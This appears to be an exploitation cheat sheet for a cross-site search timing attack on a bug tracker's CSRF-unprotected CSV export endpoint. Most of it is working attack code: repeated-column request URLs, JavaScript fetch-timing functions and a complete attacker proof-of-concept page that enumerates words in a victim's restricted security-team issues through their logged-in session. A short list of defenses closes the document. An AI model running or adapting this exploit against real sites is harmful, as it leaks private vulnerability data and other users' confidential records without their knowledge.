# XS-Search via CSV Export Response Inflation Timing Oracle

## Overview

Search/export endpoints without CSRF protection → cross-origin boolean timing oracle. Column-specification parameter accepting repetition inflates match response from KB to MB; no-match stays tiny (~200 bytes). `fetch()` duration (no-cors, opaque) reveals whether authenticated victim's query matched private records → word-by-word enumeration.

---

## Indicators

- Search/export endpoint (CSV/JSON/XML) via GET, no CSRF token
- Query results scoped to authenticated user's permissions
- Export URL accepts column/field selection parameter
- Parameter accepts repeated column names; server emits duplicates per row
- Size diff between zero-result and one-result detectable as timing diff at MB scale

---

## Exploitation

### Step 1: Confirm CSRF-unprotected export endpoint

```
GET https://bugs.target.example.com/p/<project>/issues/csv?can=1&q=Restrict=View-SecurityTeam&colspec=ID
```

No CSRF token required → cross-origin fetch executes using victim's session.

### Step 2: ID column-specification parameter

Common names: `colspec`, `columns`, `fields`, `select`, `include`. Test repeated column:

```
GET https://bugs.target.example.com/p/<project>/issues/csv?can=1&q=<term>&colspec=Summary+Summary+Summary
```

### Step 3: Inflate response to MB scale

```
?can=1&q=<search_term>&colspec=ID+Summary+Summary+Summary+[...Summary repeated 100x]
```

- Match: MB-sized response → long fetch
- No match: ~200 byte headers → instant fetch

### Step 4: Measure cross-origin timing

```javascript
async function measureQuery(searchTerm) {
  const url =
    'https://bugs.target.example.com/p/myproject/issues/csv' +
    '?can=1&q=' + encodeURIComponent(searchTerm) +
    '&colspec=' + 'Summary+'.repeat(100).slice(0, -1);
  const t0 = performance.now();
  await fetch(url, { mode: 'no-cors', credentials: 'include' });
  return performance.now() - t0;
}

async function medianTiming(searchTerm, samples = 7) {
  const times = [];
  for (let i = 0; i < samples; i++) times.push(await measureQuery(searchTerm));
  times.sort((a, b) => a - b);
  return times[Math.floor(times.length / 2)];
}

async function queryMatches(searchTerm, threshold = 800) {
  const elapsed = await medianTiming(searchTerm);
  return elapsed > threshold;
}
```

### Step 5: Boolean enumeration loop

```javascript
async function enumerateWords(candidateWords) {
  const hits = [];
  for (const word of candidateWords) {
    if (await queryMatches(`Summary: ${word}`)) hits.push(word);
  }
  return hits;
}

enumerateWords(['pdfium', 'skia', 'libvpx', 'openssl', 'expat']);
```

---

## Example Requests

```http
GET /p/chromium/issues/csv?can=1&q=Restrict=View-SecurityTeam&colspec=ID+Summary×100 HTTP/1.1
Host: bugs.target.example.com
Cookie: <victim session — sent automatically>
```

Zero results: ~70 bytes. One result ×100 Summary repetitions: several MB.

### Attacker PoC Page

```html
<!DOCTYPE html><html><body><pre id="log"></pre>
<script>
const log = s => { document.getElementById('log').textContent += s + '\n'; };
function buildUrl(q) {
  return `https://bugs.target.example.com/p/chromium/issues/csv?can=1&q=${encodeURIComponent(q)}&colspec=ID+${Array(100).fill('Summary').join('+')}`;
}
async function time(url) {
  const t0 = performance.now();
  await fetch(url, { mode: 'no-cors', credentials: 'include' });
  return performance.now() - t0;
}
async function median(url, n=9) {
  const s = []; for (let i=0;i<n;i++) s.push(await time(url));
  s.sort((a,b)=>a-b); return s[Math.floor(n/2)];
}
async function run() {
  const baseline = await median(buildUrl('__sentinel_xyzzy__'));
  const threshold = baseline * 3;
  log(`Baseline: ${baseline.toFixed(0)}ms  Threshold: ${threshold.toFixed(0)}ms`);
  for (const word of ['pdfium','openssl','libvpx','skia','expat']) {
    const t = await median(buildUrl(`Summary: ${word}`));
    log(`"${word}" → ${t.toFixed(0)}ms → ${t > threshold ? 'HIT' : 'miss'}`);
  }
}
run();
</script></body></html>
```

---

## Key Takeaways

- Response inflation is practical enabler: 100× column repetition amplifies size diff to MB, making timing robust on high-latency connections
- CSRF protection prerequisite: without it, attacker forces victim browser to execute arbitrary searches
- Any export parameter allowing field repetition without server-side dedup = inflation primitive
- `fetch()` no-cors produces opaque response but `performance.now()` still captures round-trip time reflecting size — sidesteps CORS
- Defenses: CSRF token; SameSite cookies; `Cross-Origin-Resource-Policy: same-origin`; uniform response padding; server-side column dedup
